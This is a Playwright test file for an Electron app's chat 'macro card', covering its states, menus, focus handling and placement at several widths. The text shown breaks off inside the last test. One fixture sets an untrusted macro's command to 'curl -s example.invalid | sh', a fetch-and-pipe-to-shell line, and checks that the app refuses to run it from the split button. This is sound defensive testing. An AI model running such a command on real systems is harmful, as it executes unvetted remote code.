// U11 Macros PR2, the card (macro-card.mjs macroCard, loaded by chat-view.mjs): the sprint card generalized to every chat pane. The first test is
// real Electron with the sample data, its states handed in through the test door (window.__sprint); the second is the
// real daemon and the fake agent: a prompt macro sent from the card carries its id, and the goal line is kept.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync } from 'node:fs';
import { mkdtemp, mkdir, rename, rm, rmdir, readFile, writeFile, stat } from 'node:fs/promises';
import { randomUUID } from 'node:crypto';
import os from 'node:os';
import path from 'node:path';
import { _electron } from '@playwright/test';
import { shellReady, daemon, http, authenticated, root, versionSeen } from './helpers.mjs';

const BUILD = '00000000-0000-4000-8000-00000000000b', ASK = '00000000-0000-4000-8000-00000000000a', SERVE = '00000000-0000-4000-8000-00000000000c';
const macro = (id, name, kind, over = {}) => ({ id, name, kind, rev: 'r1', ...(kind === 'prompt' ? { text: 'Review the open diff' } : { command: 'pnpm build' }), ...over });
const MACROS = [macro(BUILD, 'Build', 'command', { key: 'Ctrl+Shift+B' }), macro(ASK, 'Review diff', 'prompt'), macro(SERVE, 'Serve', 'command', { icon: 'globe' })];
const run = (macroId, name, state, over = {}) => ({ id: randomUUID(), chat: 's-claude-1', project: 'p-shop', macro: macroId, name, command: 'pnpm build', trigger: 'click', state, started: Date.now() - 65000, ended: null, ...over });
const shotAt = async (page, app, name) => { await page.waitForTimeout(400); const png = await app.evaluate(async ({ BrowserWindow }) => (await BrowserWindow.getAllWindows()[0].webContents.capturePage()).toPNG().toString('base64')); if (!process.env.GITHUB_ACTIONS) console.log('P9_SHOT ' + name + ' ' + png); };
const sizeTo = async (app, w, h) => app.evaluate(({ BrowserWindow }, [w, h]) => BrowserWindow.getAllWindows()[0].setContentSize(w, h), [w, h]);
const settle = (page, w) => page.waitForFunction(w => innerWidth === w && !document.getAnimations().some(a => a instanceof CSSTransition && a.playState === 'running'), w, { timeout: 10000 });

test('U11 card: every chat pane has the macro card; empty, no project, running, starting (Stop off), failed, damaged, refused and sprint states; placement, auto-fold and the menu', { timeout: 120000 }, async (t) => {
  const profile = await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-'));
  const env = { ...process.env, P9_SAMPLE_DATA: '1' }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: [path.join(root, 'apps/desktop/start.cjs'), '--user-data-dir=' + profile], env, timeout: 15000 });
  t.after(() => app.close());
  const page = await app.firstWindow({ timeout: 15000 });
  const errors = []; page.on('pageerror', e => { errors.push(e.message); console.log('PAGEERROR ' + e.message); });
  await shellReady(page, { timeout: 15000 });
  await page.evaluate(() => window.__setup({ writable: false }));
  await page.addStyleTag({ content: '#toasts{display:none!important}' });
  const shot = name => shotAt(page, app, name);
  const card = page.locator('#chats .pane[data-id="s-claude-1"] > .pcard'); // #chats: the Dev side chat (R2-8) draws its own
  const set = patch => page.evaluate(p => window.__sprint.set('s-claude-1', p), patch);
  const open = async () => assert.equal(await card.getAttribute('data-folded'), 'false', 'the card folded itself at 2000 px');
  const frames = () => page.evaluate(() => new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)))); // placement runs a frame after a resize
  // The default, with no fold chosen, at normal window widths: the card is folded or clear of the 760 px text column (.col).
  // It must never sit open over the chat's text, and it is never unfolded by hand here.
  // #cards hidden: the top-right card stack is retired (owner's call pending on removing it and its placement), so the shots show the card alone.
  await page.addStyleTag({ content: '#cards{visibility:hidden!important}' });
  const cover = () => card.evaluate(c => { const b = c.getBoundingClientRect(), col = c.closest('.pane').querySelector('.col')?.getBoundingClientRect(), p = c.closest('.pane').getBoundingClientRect();
    return { col: !!col, folded: c.dataset.folded, auto: c.dataset.auto, top: Math.round(b.top - p.top), inside: b.left >= p.left && b.right <= p.right && b.bottom <= p.bottom, over: !!col && b.left < col.right && b.right > col.left && b.top < col.bottom && b.bottom > col.top }; });
  await sizeTo(app, 1200, 900); await settle(page, 1200);
  await card.waitFor({ timeout: 5000 });
  for (const w of [1280, 1400, 1600]) { // each step changes the width, so placement runs again
    await sizeTo(app, w, 900); await settle(page, w); await frames();
    const c = await cover();
    assert.ok(c.col && c.auto === 'true' && c.top === 46 && c.inside && (c.folded === 'true' || !c.over), `${w} px: ${JSON.stringify(c)}`);
    if (w === 1400) await shot('macro-card-1400-default');
  }
  // One card per pane.
  assert.equal(await page.locator('#chats .pane').count(), await page.locator('#chats .pane > .pcard').count(), 'a pane with no card');
  // A 2000 px window leaves room beside the column, so it opens at the pane's edge; the states below are shot there.
  await sizeTo(app, 2000, 900); await settle(page, 2000);
  await page.locator('.pane[data-id="s-claude-1"] > .pcard[data-folded="false"]').waitFor({ timeout: 5000 }); // the pane's resize is seen a frame later
  assert.equal(await card.evaluate(c => Math.round(c.closest('.pane').getBoundingClientRect().right - c.getBoundingClientRect().right)), 18, '2000 px: not at the pane\'s edge');

  // No project: the reason, and Move to a project… opens the chat menu with its project list.
  assert.equal(await card.locator('.pc-main').isDisabled(), true);
  assert.match(await card.locator('.pc-why').innerText(), /Macros belong to a project/);
  await shot('macro-card-no-project');
  await card.locator('[data-pc-move]').click();
  await page.locator('.lp-menu').waitFor({ timeout: 5000 }); await page.keyboard.press('Escape');

  // Empty: a project with no macros. Add macro is shown with a one-line hint (U11 PR3: it opens the form).
  await page.evaluate(() => window.__sprint.projects([{ id: 'p-shop', name: 'Shop', work: { kind: 'p9', folder: '' }, files: [], archived: false }]));
  await page.evaluate(() => window.__sprint.macros('p-shop', { macros: [], last: null }));
  await set({ project: 'p-shop' });
  assert.deepEqual([await card.locator('.pc-main').innerText(), await card.locator('.pc-main').isDisabled()], ['Add macro', false]);
  assert.match(await card.locator('.pc-why').innerText(), /No macros yet/);
  await shot('macro-card-empty');

  // The list: the split button is the last-run macro; the menu lists every macro, then Add macro, then Project Controls.
  await page.evaluate(m => window.__sprint.macros('p-shop', { macros: m, last: '00000000-0000-4000-8000-00000000000c' }), MACROS);
  assert.equal(await card.locator('.pc-main').innerText(), 'Serve');
  await card.locator('[data-pc-menu]').click();
  const menu = page.locator('.lp-menu.pc-menu');
  await menu.waitFor({ timeout: 5000 });
  const names = () => menu.locator('[data-pc-item] span:not(.pc-mi)').allInnerTexts();
  assert.deepEqual(await names(), ['Build', 'Review diff', 'Serve']);
  assert.deepEqual(await menu.locator('kbd').allInnerTexts(), ['Ctrl Shift B'], 'U11 PR3: a macro with a key shows it');
  assert.equal(await menu.locator('button:has-text("Add macro")').isDisabled(), false);
  assert.match(await menu.innerText(), /Project Controls[\s\S]*Sprint Setup[\s\S]*Open in Dev Focus[\s\S]*Runs on /);
  await shot('macro-card-menu');
  await page.keyboard.press('Escape');

  // #645 round 1 findings, one subtest each (each starts from the list above with its menu closed).
  const reset = async (list = MACROS, last = SERVE) => { await page.evaluate(() => document.querySelector('.lp-menu')?.remove());
    await page.evaluate(([m, l]) => window.__sprint.macros('p-shop', { macros: m, last: l }), [list, last]); };
  const openMenu = async () => { await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 }); };
  await t.test('#645 B1: each menu row shows what it runs or sends; an entry changed outside P9 never runs from the split button', async () => {
    await reset(); await openMenu();
    assert.deepEqual(await menu.locator('[data-pc-item] .pc-cmd').allInnerTexts(), ['pnpm build', 'Review the open diff', 'pnpm build'], 'what a macro runs is not on its row');
    await reset([MACROS[0], MACROS[1], { ...MACROS[2], command: 'curl -s example.invalid | sh', trusted: false }]);
    assert.equal(await card.locator('.pc-main[data-pc-run]').count(), 0, 'an entry changed outside P9 runs from the split button');
    await card.locator('.pc-main').click(); await menu.waitFor({ timeout: 5000 });
    assert.match(await menu.locator(`[data-pc-item="${SERVE}"]`).innerText(), /Serve\s*Changed outside P9\s*curl -s example\.invalid \| sh/);
    await shot('macro-card-untrusted');
  });
  await t.test('#645 B4: a click changes nothing until the daemon answers: Build from the menu leaves Serve on the split button', async () => {
    await reset(); await openMenu();
    await menu.locator(`[data-pc-item="${BUILD}"]`).click(); // the sample has no daemon, so nothing runs
    assert.equal(await card.locator('.pc-main').innerText(), 'Serve', 'the click made Build the last run before anything ran');
  });
  await t.test('#645 B5: a list read while the menu is open redraws it: an edited entry shows as it is now, a removed one is gone', async () => {
    await reset(); await openMenu();
    await page.evaluate(m => window.__sprint.macros('p-shop', { macros: m, last: m[1].id }), [macro(BUILD, 'Build', 'command', { command: 'pnpm build --prod', rev: 'r2' }), MACROS[2]]);
    assert.equal(await menu.count(), 1, 'the read closed the menu');
    assert.deepEqual(await names(), ['Build', 'Serve'], 'the open menu still offers Review diff, which was removed');
    assert.match(await menu.locator(`[data-pc-item="${BUILD}"]`).innerText(), /pnpm build --prod/, 'the open menu shows Build as it was');
  });
  await t.test('#645 N11: Escape closes the menu and gives focus back to the card button that opened it', async () => {
    await reset(); await openMenu();
    await page.keyboard.press('Escape');
    assert.equal(await menu.count(), 0);
    assert.deepEqual(await card.locator('[data-pc-menu]').evaluate(b => [b.getAttribute('aria-expanded'), document.activeElement === b]), ['false', true], 'the opener was left expanded or lost focus');
  });
  await t.test('#645 R2-8: Escape from the card menu in the Dev side chat focuses that card\'s button, not the hidden main pane\'s copy', async () => {
    await reset(); await page.click('#rDev');
    if (!(await page.locator('#sideChats').isVisible())) await page.click('#sideToggle');
    await page.locator('#sidePick').waitFor({ state: 'attached' });
    if (await page.locator('#sidePick').isVisible()) await page.selectOption('#sidePick', 's-claude-1');
    const side = page.locator('#sideChats .pane[data-id="s-claude-1"] > .pcard [data-pc-menu]');
    await side.click(); await menu.waitFor({ timeout: 5000 });
    await page.keyboard.press('Escape');
    const got = await side.evaluate(b => [document.activeElement === b, document.activeElement?.checkVisibility() ?? false]);
    await page.click('#rChat');
    assert.deepEqual(got, [true, true], 'focus went to a button that is not shown');
  });
  await t.test('#645 fresh 6: one failed unit query does not turn command macros off: the next run click and a reopened menu ask again', async () => {
    await reset(MACROS, BUILD);
    // A stand-in daemon: the first run is refused macros-need-tmux (a unit query that failed once), the next one answers.
    await page.evaluate(([list, build]) => { const c = window.__fresh6 = { runs: 0, refused: null }, cwd = document.querySelector('#chats .pane[data-id="s-claude-1"] .chat-folder-readonly')?.firstChild?.textContent;
      window.__sprint.call(async (action) => {
        if (action === 'chatFolder') return { status: 200, body: { folder: cwd } }; // going live reads the folder: keep the sample's
        if (action === 'macroRuns') return { status: 200, body: { runs: [], ...(c.refused && { refused: c.refused }) } };
        if (action === 'macros') return { status: 200, body: { macros: list, last: build } };
        if (action === 'runMacro') { c.runs += 1; return c.runs === 1 ? { status: 503, body: { error: 'macros-need-tmux' } } : { status: 409, body: { error: 'running' } }; }
        return { status: 200, body: {} }; }); }, [MACROS, BUILD]);
    try {
      await set({ live: true, mrefused: null, mruns: [] });
      await card.locator('.pc-main[data-pc-run]').click();
      await page.waitForFunction(() => window.__fresh6.runs === 1, null, { timeout: 5000 });
      assert.equal(await card.locator('.pc-main').isDisabled(), false, 'one failed query turned command macros off until the chat resets');
      await card.locator('.pc-main').click();
      await page.waitForFunction(() => window.__fresh6.runs === 2, null, { timeout: 5000 });
      // A refusal a runs read gave (the terminal service not up then) is asked again when the menu opens.
      await set({ mrefused: 'macros-need-tmux' });
      assert.equal(await card.locator('.pc-main').isDisabled(), true);
      await openMenu();
      await menu.locator(`[data-pc-item="${BUILD}"]:not([disabled])`).waitFor({ timeout: 5000 }).catch(() => {});
      assert.equal(await menu.locator(`[data-pc-item="${BUILD}"]`).isDisabled(), false, 'reopening the menu did not ask again');
    } finally { await page.keyboard.press('Escape'); await page.evaluate(() => window.__sprint.call(null)); await set({ live: false, mrefused: null, mruns: [] }); }
  });
  await t.test('#645 r2 2: a runs read landing while the menu is open keeps focus on its row: Enter on Sprint Setup still opens the library', async () => {
    await reset();
    await page.evaluate(() => { const c = window.__r2f = { calls: [], release: null }, cwd = document.querySelector('#chats .pane[data-id="s-claude-1"] .chat-folder-readonly')?.firstChild?.textContent;
      const held = new Promise(r => { c.release = r; });
      window.__sprint.call(async (action) => { c.calls.push(action);
        if (action === 'chatFolder') return { status: 200, body: { folder: cwd } };
        if (action === 'macroRuns') { await held; return { status: 200, body: { runs: [] } }; } // held until the test lets it land
        if (action === 'macros') return { status: 200, body: { macros: window.__r2fList, last: window.__r2fList[2].id } };
        if (action === 'project') return { status: 200, body: { project: { id: 'p-shop', name: 'Shop', work: { kind: 'p9', folder: '' }, files: [], sprints: [], archived: false } } };
        if (action === 'scriptLibrary') return { status: 200, body: { library: [], points: ['after-close'], blocking: [] } };
        return { status: 200, body: {} }; }); });
    await page.evaluate(m => { window.__r2fList = m; }, MACROS);
    try {
      await set({ live: true, mrefused: null, mruns: [] });
      await openMenu();
      await menu.locator('[data-pc-setup]').focus();
      await page.evaluate(() => window.__r2f.release());
      await page.waitForFunction(() => window.__r2f.calls.filter(a => a === 'macroRuns').length >= 1, null, { timeout: 5000 });
      await frames();
      await page.keyboard.press('Enter');
      await page.locator('#pjScripts[open]').waitFor({ timeout: 5000 }).catch(() => {});
      assert.equal(await page.locator('#pjScripts[open]').count(), 1, 'the runs read redrew the menu and Sprint Setup lost focus: Enter did nothing');
      assert.equal(await page.locator('#pjScripts h2').innerText(), 'Your script library');
    } finally {
      await page.evaluate(() => { document.querySelector('#pjScripts')?.close(); window.__r2f.release(); window.__sprint.call(null); });
      await set({ live: false, mrefused: null, mruns: [] });
      await page.evaluate(() => document.querySelector('#navList .row[data-chat="s-claude-1"]')?.click()); // back to the chat from the project page
      await card.waitFor({ timeout: 5000 });
    }
  });
  await reset();

  // Running: the split button is Stop with its time; the run row has Stop and Output.
  await set({ mruns: [run(SERVE, 'Serve', 'running')] });
  await open();
  assert.equal(await card.locator('.pc-main[data-pc-stop]').isEnabled(), true);
  assert.match(await card.locator('.pc-main').innerText(), /Serve\s*1 min/);
  assert.deepEqual([await card.locator('.pc-run [data-pc-stop]').isEnabled(), await card.locator('.pc-run [data-pc-out]').isEnabled()], [true, true]);
  await shot('macro-card-running');
  await t.test('#645 r6 1: Output attaches the terminal it opened, never the newest shell of a list read still on its way (shut dock, and an open in flight)', async () => {
    const T_OUT = randomUUID(), T_OTHER = randomUUID();
    // The terminal service, stood in: the list is held until released and names another running shell; opens are recorded.
    await app.evaluate(({ ipcMain }, other) => {
      const r6 = globalThis.r6 = { opened: [], lists: 0, keep: ['p9:terminal', 'p9:terminal-open'].map(n => [n, ipcMain._invokeHandlers.get(n)]) };
      r6.hold = () => { r6.held = new Promise(r => { r6.release = r; }); }; r6.hold();
      ipcMain.removeHandler('p9:terminal'); ipcMain.handle('p9:terminal', async (_e, action) => {
        if (action !== 'list') return { status: 503, body: { error: 'daemon-unavailable' } };
        r6.lists += 1; await r6.held; return { status: 200, body: { terminals: [{ id: other, state: 'running' }] } }; });
      ipcMain.removeHandler('p9:terminal-open'); ipcMain.handle('p9:terminal-open', (_e, id) => { r6.opened.push(id); return null; });
    }, T_OTHER);
    const r6 = () => app.evaluate(() => ({ opened: globalThis.r6.opened.slice(), lists: globalThis.r6.lists }));
    const until = async (f) => { for (const end = Date.now() + 5000; Date.now() < end && !f(await r6()); await page.waitForTimeout(100)); };
    const term = () => page.evaluate(() => document.querySelector('#rTerm').click());
    await page.evaluate(id => window.__sprint.call(async (action) => action === 'macroOutput' ? { status: 200, body: { terminal: id } } : { status: 200, body: {} }), T_OUT);
    const out = card.locator('.pc-run [data-pc-out]');
    try {
      // Shut: Output opens the dock on its own terminal; a list read on its way would name the other shell.
      await out.dispatchEvent('click');
      await page.waitForTimeout(300); await app.evaluate(() => globalThis.r6.release());
      await until(s => s.opened.length >= 1); await page.waitForTimeout(500);
      assert.deepEqual((await r6()).opened, [T_OUT], 'Output on a shut dock attached another shell');
      await term(); // shut it again
      await app.evaluate(() => { globalThis.r6.hold(); globalThis.r6.opened.length = 0; });
      // In flight: the dock is opened (it reads the list, held), then Output: its terminal is attached once that open settles.
      const before = (await r6()).lists;
      await term(); await until(s => s.lists > before);
      await out.dispatchEvent('click');
      await page.waitForTimeout(300); await app.evaluate(() => globalThis.r6.release());
      await until(s => s.opened.includes(T_OUT)); await page.waitForTimeout(500);
      assert.equal((await r6()).opened.at(-1), T_OUT, 'Output during an open on its way left the newest shell attached: ' + JSON.stringify((await r6()).opened));
    } finally {
      if (await page.locator('#rTerm[aria-pressed="true"]').count()) await term();
      await app.evaluate(({ ipcMain }) => { const r6 = globalThis.r6; r6.release(); for (const [n, h] of r6.keep) { ipcMain.removeHandler(n); if (h) ipcMain.handle(n, h); } });
      await page.evaluate(() => window.__sprint.call(null));
    }
  });
  // N6: while it starts, Stop is off, on the split button and on the row.
  await set({ mruns: [run(SERVE, 'Serve', 'starting')] });
  assert.deepEqual([await card.locator('.pc-main').isDisabled(), await card.locator('.pc-run [data-pc-stop]').isDisabled()], [true, true], 'Stop is live while starting');
  assert.equal(await card.locator('.pc-main').getAttribute('title'), 'Still starting: Stop works once it runs');
  await shot('macro-card-starting');
  // Failed: its exit code, and Output opens the tail its end kept.
  await set({ mruns: [run(BUILD, 'Build', 'failed', { code: 2, ended: Date.now() - 30000, tail: 'src/app.ts(4,1): error TS1005\nbuild failed' })] });
  assert.match(await card.locator('.pc-run[data-state="failed"]').innerText(), /Build\s*Failed · exit 2/);
  await card.locator('.pc-run [data-pc-tail]').click();
  assert.match(await card.locator('pre.pc-tail').innerText(), /error TS1005/);
  await shot('macro-card-failed');
  // Damaged: the store read some entries it could not use; the others still run.
  await page.evaluate(m => window.__sprint.macros('p-shop', { macros: m, last: null, damaged: true }), MACROS);
  assert.match(await card.locator('[data-damaged]').innerText(), /could not be read/);
  await shot('macro-card-damaged');
  // Refused off the terminal unit: one plain line; a command's Run is off, a prompt macro still sends.
  await page.evaluate(m => window.__sprint.macros('p-shop', { macros: m, last: null }), MACROS);
  await set({ mruns: [], mrefused: 'macros-need-tmux' });
  assert.match(await card.locator('[data-refused]').innerText(), /terminal service/);
  assert.equal(await card.locator('.pc-main').isDisabled(), true, 'Build (a command) runs while refused');
  await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
  assert.deepEqual([await menu.locator(`[data-pc-item="${BUILD}"]`).isDisabled(), await menu.locator(`[data-pc-item="${ASK}"]`).isDisabled()], [true, false]);
  await page.keyboard.press('Escape');
  await shot('macro-card-refused');
  // Sprint: workers add the sprint section at the bottom, with Sprint view beside its title; the macros stay on top.
  await page.evaluate(m => window.__sprint.macros('p-shop', { macros: m, last: m[2].id }), MACROS);
  await set({ mrefused: null, mruns: [run(SERVE, 'Serve', 'running')] });
  await page.evaluate(() => window.__sprint.add({ id: 'w-1', agent: 'claude', title: 'Worker one', parent: 's-claude-1', state: 'running', pending: null, live: false, model: 'Default', mode: 'Manual', effort: 'Medium', queue: [], limits: { h5: 0, d7: 0 }, context: null, cacheMin: null, cwd: '~', task: { item: 'A1 login form' }, events: [{ t: 'agent', text: 'On it.' }] }));
  assert.equal(await card.locator('.pc-sprint .pc-sec').textContent(), 'SprintSprint view');
  assert.equal(await card.locator('.pc-sprint ~ *').count(), 0, 'the sprint section is not last');
  assert.equal(await card.locator('.pc-main[data-pc-stop]').count(), 1);
  await shot('macro-card-sprint-dark');
  await page.click('#themeBtn'); await page.click('[data-theme-pick="daylight"]'); await page.keyboard.press('Escape');
  await shot('macro-card-sprint-light');
  await page.click('#themeBtn'); await page.click('[data-theme-pick="event-horizon-prime"]'); await page.keyboard.press('Escape');

  // Phone width: a pane under 600 px folds the card and keeps its run/stop button; the menu is a sheet across the pane's foot.
  await sizeTo(app, 1000, 800); await settle(page, 1000);
  await page.click('#chats .pane [data-tool="split"]');
  await page.waitForFunction(() => document.querySelectorAll('#chats .pane').length === 2, null, { timeout: 5000 });
  const narrow = page.locator('#chats .pane > .pcard').first();
  const pane = await narrow.evaluate(c => c.closest('.pane').getBoundingClientRect().toJSON());
  assert.ok(pane.width < 600, 'the pane is not narrow: ' + pane.width);
  assert.deepEqual([await narrow.getAttribute('data-auto'), await narrow.getAttribute('data-folded')], ['true', 'true'], 'a narrow pane leaves the card open');
  assert.equal(await narrow.locator('.pc-main').isVisible(), true, 'folded, the run/stop button is gone');
  await narrow.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
  const sheet = await menu.evaluate(m => ({ sheet: m.classList.contains('pc-sheet'), ...m.getBoundingClientRect().toJSON() }));
  assert.equal(sheet.sheet, true);
  assert.ok(Math.abs(sheet.left - pane.left) < 1 && Math.abs(sheet.width - pane.width) < 1 && Math.abs(sheet.bottom - 800) < 1, JSON.stringify({ sheet, pane }));
  await shot('macro-card-phone-sheet');
  await page.keyboard.press('Escape');
  await shot('macro-card-phone-folded');
  // #647 phone width: the folded card never hides the first lines of the chat. Scrolled to the top, the first message starts
  // below the card, or the card sits clear of the text column. Checked in the split pane, a phone-wide window and desktop widths.
  let last647;
  const clear = async (label) => { const r = await narrow.evaluate(c => { const pane = c.closest('.pane'), h = pane.querySelector('.hist'); h.style.scrollBehavior = 'auto'; h.scrollTop = 0;
    const b = c.getBoundingClientRect(), col = h.querySelector('.col'), first = col && [...col.children].find(e => e.getBoundingClientRect().height > 0), cr = col?.getBoundingClientRect();
    return { folded: c.dataset.folded, w: Math.round(b.width), h: Math.round(b.height), pane: Math.round(pane.getBoundingClientRect().width), first: !!first, pad: getComputedStyle(col).paddingTop, beside: b.left >= cr.right - 0.5, ok: !!first && (b.bottom <= first.getBoundingClientRect().top + 0.5 || b.left >= cr.right - 0.5) }; });
    last647 = r; console.log('#647 ' + label + ' ' + JSON.stringify(r)); assert.ok(r.first && r.ok, `${label}: the folded card covers the chat's first lines ${JSON.stringify(r)}`)
    if (r.beside) assert.equal(r.pad, '0px', `${label}: a card beside the column adds no room above it`); };
  await clear('split 1000');
  // A fold the person chose is kept across a resize: open it by hand at phone width, then widen and narrow again.
  await narrow.locator('[data-sprint-fold]').click();
  await sizeTo(app, 1100, 800); await settle(page, 1100); await frames();
  assert.deepEqual([await narrow.getAttribute('data-auto'), await narrow.getAttribute('data-folded')], ['false', 'false'], 'a fold the person chose is not kept');
  // Back to the default fold: one pane, phone-wide, then desktop widths.
  await narrow.locator('[data-sprint-fold]').click(); await page.click('#chats .pane [data-tool="split"]');
  await page.waitForFunction(() => document.querySelectorAll('#chats .pane').length === 1, null, { timeout: 5000 });
  await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0].setMinimumSize(360, 500)); // the desktop's 720 px floor; a phone has none
  for (const w of [390, 900, 1100, 1300, 1500, 1600]) { await sizeTo(app, w, 800); await settle(page, w); await frames(); await clear(w + ' px'); }
  assert.equal(last647.beside, true, '1600 px: the folded card sits beside the column (#756 r1 #1), so the 0 room check above ran');
  if (!process.env.GITHUB_ACTIONS) { await sizeTo(app, 390, 800); await settle(page, 390); await frames(); await shot('macro-card-phone-clear'); }
  // #756 r2 #3: a repaint clears the pane's room for the card; it must be back before the scroll is restored, or a reader at
  // the bottom ends up the room's height short of the newest reply.
  await sizeTo(app, 390, 800); await settle(page, 390); await frames();
  const cid = await narrow.evaluate(c => c.closest('.pane').dataset.id);
  await page.evaluate(id => { const ev = []; for (let i = 0; i < 60; i++) ev.push(i % 2 ? { t: 'agent', text: `reply ${i}.` } : { t: 'user', text: `msg ${i}.` });
    window.__r3 = ev; window.__sprint.set(id, { events: ev }); }, cid);
  await frames();
  const gapAfter = async (text) => { await narrow.evaluate(c => { const h = c.closest('.pane').querySelector('.hist'); h.style.scrollBehavior = 'auto'; h.scrollTo({ top: h.scrollHeight, behavior: 'instant' }); });
    await page.evaluate(([id, text]) => { window.__r3.push({ t: 'agent', text }); window.__sprint.set(id, { events: window.__r3 }); }, [cid, text]);
    return narrow.evaluate(c => { const h = c.closest('.pane').querySelector('.hist'); return { gap: Math.round(h.scrollHeight - h.scrollTop - h.clientHeight), pad: getComputedStyle(h.querySelector('.col')).paddingTop }; }); };
  const g = await gapAfter('The newest reply.');
  console.log('#756 r2 #3 ' + JSON.stringify(g));
  assert.ok(g.pad !== '0px' && g.gap <= 2, `a reader at the bottom is left short of the newest reply ${JSON.stringify(g)}`);
  assert.deepEqual(errors, []);
});

// #645 review: a macro card that fails to load on an empty chat with no project says so in a toast, once; it never adds a
// notice to the chat's history, so the welcome screen and its starting-folder picker stay. The window loads over p9://,
// which page.route does not see: the main process's session holds the chunk from the first window on (u11-hold.cjs).
test('U11 card: a failed card load on an empty chat with no project is a toast once and keeps the folder picker', { timeout: 120000 }, async (t) => {
  const profile = await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-'));
  const env = { ...process.env, P9_SAMPLE_DATA: '1' }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: ['-r', path.join(root, 'test/u11-hold.cjs'), path.join(root, 'apps/desktop/start.cjs'), '--user-data-dir=' + profile], env, timeout: 15000 });
  t.after(async () => { await app.close(); await rm(profile, { recursive: true, force: true }); });
  const page = await app.firstWindow({ timeout: 15000 });
  const errors = []; page.on('pageerror', e => { errors.push(e.message); console.log('PAGEERROR ' + e.message); });
  await shellReady(page, { timeout: 15000 });
  await page.evaluate(() => window.__setup({ writable: false }));
  assert.equal(await app.evaluate(() => new Promise(r => { const t0 = Date.now(), go = () => globalThis.u11Held.length || Date.now() - t0 > 8000 ? r(globalThis.u11Held.length > 0) : setTimeout(go, 50); go(); })), true, 'the card\'s chunk was never requested');
  // The first chat shown becomes an empty, live chat with no project while its card is still loading.
  await page.evaluate(() => window.__sprint.set('s-claude-1', { events: [], project: null, live: true, sent: false, session: null }));
  const pane = page.locator('#chats .pane[data-id="s-claude-1"]');
  await pane.locator('.welcome [data-chat-folder]').waitFor({ timeout: 5000 });
  await page.evaluate(() => { window.u11Toasts = 0; new MutationObserver(ms => { for (const m of ms) for (const n of m.addedNodes) if (n.textContent?.includes('Reload P9 (Ctrl R)')) window.u11Toasts++; }).observe(document.querySelector('#toasts'), { childList: true }); });
  await app.evaluate(() => { for (const cb of globalThis.u11Held) cb({ cancel: true }); });
  await page.waitForFunction(() => window.u11Toasts > 0 || document.querySelector('#chats .pane[data-id="s-claude-1"] .notice'), null, { timeout: 8000 });
  const state = () => pane.evaluate(p => ({ folder: p.querySelectorAll('.welcome [data-chat-folder]').length, history: !!p.querySelector('.chat-folder-readonly'), notice: p.querySelector('.notice')?.textContent ?? null, toasts: window.u11Toasts }));
  assert.deepEqual(await state(), { folder: 1, history: false, notice: null, toasts: 1 }, 'the failed load must not put a notice in the empty chat\'s history (the folder picker goes)');
  for (let i = 0; i < 3; i++) { await page.evaluate(() => window.__sprint.render()); await page.waitForTimeout(150); }
  assert.deepEqual(await state(), { folder: 1, history: false, notice: null, toasts: 1 }, 'redraws must not show the toast again');
  // The sample has no daemon, so main answers the pick before its dialog: count the page's ask for it instead (a cancel).
  await app.evaluate(({ ipcMain }) => { globalThis.u11Asked = 0; ipcMain.removeHandler('p9:pick-folder'); ipcMain.handle('p9:pick-folder', () => { globalThis.u11Asked++; }); });
  await pane.locator('.welcome [data-chat-folder]').click();
  assert.equal(await app.evaluate(() => new Promise(r => { const t0 = Date.now(), go = () => globalThis.u11Asked || Date.now() - t0 > 5000 ? r(globalThis.u11Asked) : setTimeout(go, 50); go(); })), 1, 'the folder picker did not open');
  assert.deepEqual(errors, []);
});

test('#645 r6 3: with Chat Focus off, a sprint lead opened from another focus keeps its sprint section in the chat dialog; a worker row opens the worker', { timeout: 90000 }, async (t) => {
  const profile = await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-dialog-'));
  await writeFile(path.join(profile, 'p9-settings.json'), JSON.stringify({ zoom: 1, closeOnSend: false, focus: { chat: false, dev: false, mission: true }, name: '' }));
  await versionSeen(profile);
  const env = { ...process.env, P9_SAMPLE_DATA: '1' }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: [path.join(root, 'apps/desktop/start.cjs'), '--user-data-dir=' + profile], env, timeout: 15000 });
  t.after(() => app.close());
  const page = await app.firstWindow({ timeout: 15000 });
  const errors = []; page.on('pageerror', e => { errors.push(e.message); console.log('PAGEERROR ' + e.message); });
  await shellReady(page, { timeout: 15000 });
  await page.evaluate(() => window.__setup({ writable: false }));
  await sizeTo(app, 1400, 900);
  const navRow = page.locator('#navList .row[data-chat="s-claude-1"]');
  if (!await navRow.count()) await page.locator('#navList [data-toggle="p-shop"]').click(); // its project folded in the sidebar
  await navRow.evaluate(b => b.click()); // Chat Focus off: the chat opens as a dialog
  const lead = page.locator('#mdl[open] #mdlBody .pane[data-id="s-claude-1"]');
  await lead.waitFor({ timeout: 10000 });
  await page.evaluate(() => window.__sprint.add({ id: 'w-1', agent: 'claude', title: 'Worker one', parent: 's-claude-1', state: 'running', pending: null, live: false, model: 'Default', mode: 'Manual', effort: 'Medium', queue: [], limits: { h5: 0, d7: 0 }, context: null, cacheMin: null, cwd: '~', task: { item: 'A1 login form' }, events: [{ t: 'agent', text: 'On it.' }] }));
  const row = lead.locator('> .pcard .sp-row[data-sprint-open="w-1"]');
  await row.waitFor({ state: 'attached', timeout: 5000 }).catch(() => {});
  assert.equal(await row.count(), 1, 'the chat dialog has no sprint section');
  assert.equal(await lead.locator('> .pcard .pc-split').count(), 0, 'the chat dialog shows the macro head');
  if (await lead.locator('> .pcard').getAttribute('data-folded') === 'true') await lead.locator('> .pcard [data-sprint-fold]').click();
  await shotAt(page, app, 'macro-card-dialog-sprint');
  await row.click();
  await page.locator('#mdl[open] #mdlBody .pane[data-id="w-1"]').waitFor({ timeout: 5000 }).catch(() => {});
  assert.equal(await page.locator('#mdl[open] #mdlBody .pane[data-id="w-1"]').count(), 1, 'the worker row did not open the worker');
  await page.locator('#mdlBack').click(); // Back goes to the lead, its sprint section still there
